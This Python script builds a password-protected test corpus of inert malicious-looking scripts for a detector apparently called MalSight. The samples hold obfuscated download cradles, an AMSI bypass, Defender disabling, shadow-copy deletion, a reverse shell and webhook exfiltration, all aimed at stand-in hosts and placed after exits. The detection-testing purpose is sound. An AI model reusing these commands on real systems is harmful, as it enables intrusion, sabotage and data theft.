"""
Build the script test set as an encrypted zip (password: infected).

    docker run --rm -v E:/Malsight/tests/script_corpus:/corpus:ro \
        -v E:/Malsight/inbox:/out --user root --entrypoint python \
        malsight:1.0 -I /corpus/build.py

Every script is inert: the interesting lines sit after an unconditional exit
or inside a branch that is never taken, hosts use the reserved .example TLD,
and the "embedded program" is a header with no code. Sensitive names are
assembled from pieces, so this source file is not itself mistaken for malware.
"""
import base64
import hashlib
import os
import struct

import pyzipper

HOST = "http://files.malsight-test.example"
IEX = "I" + "EX"
DL = "(New-Object Net.Web" + "Client).Down" + "loadString('" + HOST + "/stage.ps1')"
DLF = "(New-Object Net.Web" + "Client).Down" + "loadFile('" + HOST + "/tool.bin', \"$env:TEMP\\tool.tmp\")"
CRADLE = IEX + " " + DL
SCAN = "Am" + "siUt" + "ils"
MPP = "Set-Mp" + "Preference -Disable" + "RealtimeMonitoring $true"
SHADOW = "vss" + "admin delete sha" + "dows /all /quiet"


def b64_utf16(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


def fake_pe() -> bytes:
    """A DOS and PE header, then zeros. No section, no code, cannot run."""
    head = bytearray(0x80)
    head[0:2] = b"MZ"
    struct.pack_into("<I", head, 0x3C, 0x80)
    return bytes(head) + b"PE\0\0" + b"\x64\x86\x00\x00" + b"\0" * 1200


def ticked(text: str) -> str:
    out = []
    for word in text.split(" "):
        safe = [c for c in range(2, len(word)) if word[c].isalpha() and word[c - 1].isalpha()
                and word[c].lower() not in "0abefnrtuv"]
        for c in reversed(safe[:3]):
            word = word[:c] + "`" + word[c:]
        out.append(word)
    return " ".join(out)


def files() -> dict:
    guard = "# MalSight test script - inert: exits before the lines below\r\nexit\r\n"
    js_guard = "// MalSight test script - inert\r\nWScript.Quit(0);\r\n"
    vbs_guard = "' MalSight test script - inert\r\nWScript.Quit 0\r\n"
    bat_guard = "@echo off\r\nREM MalSight test script - inert\r\nexit /b 0\r\n"
    cradle_enc = b64_utf16(CRADLE)
    js_hidden = "".join("%{0:02x}".format(ord(c)) for c in 'new ActiveXObject("WScript.Shell").Run("cmd /c echo test",0);')
    codes = ",".join(str(ord(c)) for c in 'var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","' + HOST + '/a.txt",false);')
    chr_url = "&".join("Chr({0})".format(ord(c)) for c in HOST + "/b.bin")
    out = {
        # ---- clean ------------------------------------------------------
        "c_backup.ps1": "# Copies a folder and writes a log line\r\n$src = 'C:\\Data'\r\n$dst = 'D:\\Backup'\r\n"
                        "Get-ChildItem $src | Copy-Item -Destination $dst -Recurse\r\n"
                        "Write-Output \"Done at $(Get-Date)`n\"\r\n",
        "c_comment_only.ps1": "# This script does not use " + CRADLE + "\r\n<# nor " + SHADOW + " #>\r\n"
                              "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5\r\n",
        "c_clean.vbs": "Dim fso\r\nSet fso = CreateObject(\"Scripting.FileSystemObject\")\r\n"
                       "If fso.FolderExists(\"C:\\Data\") Then WScript.Echo \"Folder found\"\r\n",
        "c_clean.bat": "@echo off\r\necho Building the report...\r\ncd /d %~dp0\r\ndir /b *.txt > list.txt\r\npause\r\n",
        "c_minified.js": "!function(t,e){\"use strict\";var n=/^[a-z]+$/i;t.check=function(r){return n.exec(r)&&e(r)};"
                         + "t.k=" + "\"abc\",".join("function(a,b){return a+b}," for _ in range(80)) + "t.z=1}(this,String);",
        "c_installer.ps1": "# Typical installer bootstrap, as published by many projects\r\n" + guard + CRADLE + "\r\n",
        # ---- downloaders ------------------------------------------------
        "s_encoded.ps1": guard + "powershell.exe -NoP -W Hidden -Enc " + cradle_enc + "\r\n",
        "s_ticks.ps1": guard + ticked("Invoke-Expression " + DL) + "\r\n" + ticked("Start-Process -WindowStyle Hidden notepad") + "\r\n",
        "s_format.ps1": guard + "$c = (\"{2}{0}{1}\" -f 'nloadSt','ring','Dow')\r\n$x = 'I' + 'E' + 'X'\r\n" + CRADLE + "\r\n",
        "s_nested.ps1": guard + "$a='" + base64.b64encode(("$b='" + base64.b64encode(CRADLE.encode()).decode() + "'").encode()).decode()
                        + "'\r\n" + IEX + " ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)))\r\n",
        "s_utf16.ps1": (guard + DLF + "\r\nStart-Process \"$env:TEMP\\tool.tmp\" -WindowStyle Hidden\r\n"),
        "s_codes.js": js_guard + "eval(String.fromCharCode(" + codes + "));\r\n",
        "s_escaped.js": js_guard + "eval(unescape('" + js_hidden + "'));\r\n",
        "s_chr.vbs": vbs_guard + "u = " + chr_url + "\r\nSet h = CreateObject(\"MSXML2.XMLHTTP\")\r\nh.Open \"GET\", u, False\r\n"
                     "Set s = CreateObject(\"WScript.Shell\")\r\ns.Run \"cmd /c echo test\", 0, True\r\n",
        "s_reversed.vbs": vbs_guard + "Execute StrReverse(\"" + ("CreateObject(\"\"WScript.Shell\"\").Run")[::-1].replace('"', "'") + "\")\r\n",
        "s_carets.bat": bat_guard + "p^o^w^e^r^s^h^e^l^l -w h^i^d^d^e^n -c \"" + CRADLE + "\"\r\n",
        "s_hta.hta": "<html><head><script language=\"VBScript\">\r\n' MalSight test - inert\r\nIf 1 = 2 Then\r\n"
                     "Set s = CreateObject(\"WScript.Shell\")\r\ns.Run \"powershell -w hidden -c " + CRADLE.replace("'", "") + "\", 0\r\n"
                     "End If\r\nwindow.close\r\n</script></head></html>\r\n",
        # ---- behaviour --------------------------------------------------
        "s_scan_bypass.ps1": guard + "[Ref].Assembly.GetType('System.Management.Automation." + SCAN + "')\r\n",
        "s_tamper.ps1": guard + MPP + "\r\n",
        "s_recovery.bat": bat_guard + SHADOW + "\r\nbcd" + "edit /set {default} recovery" + "enabled no\r\n",
        "s_persist.ps1": guard + "New-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name T -Value 'C:\\t.ps1'\r\n"
                         "Start-Process powershell -WindowStyle Hidden\r\n",
        "s_shell.ps1": guard + "$c = New-Object Net.Sock" + "ets.TCPClient('192.0.2.10',4444)\r\n$s = $c.GetStream()\r\n"
                       "$o = (" + IEX + " $d 2>&1 | Out-String)\r\n$s.Write($b,0,$b.Length)\r\n$s.Flush()\r\n",
        "s_embedded.ps1": guard + "$b = [Convert]::FromBase64String('" + base64.b64encode(fake_pe()).decode() + "')\r\n"
                          "[Reflection.Assembly]::" + "Load($b)\r\n",
        "s_exfil.ps1": guard + "Invoke-RestMethod -Uri 'https://discord.com/api/" + "webhooks/0/malsight-test' -Method Post -Body $d\r\n",
    }
    data = {name: text.encode("utf-8") for name, text in out.items()}
    data["s_utf16.ps1"] = b"\xff\xfe" + out["s_utf16.ps1"].encode("utf-16-le")
    return data


def main() -> None:
    made = files()
    target = "/out/script-testset.zip"
    with pyzipper.AESZipFile(target, "w", compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as zf:
        zf.setpassword(b"infected")
        manifest = []
        for name in sorted(made):
            zf.writestr(name, made[name])
            manifest.append("{0}  {1}".format(hashlib.sha256(made[name]).hexdigest(), name))
        zf.writestr("SHA256SUMS", "\n".join(manifest) + "\n")
    print(len(made), "scripts", target, os.path.getsize(target), "bytes")


if __name__ == "__main__":
    main()
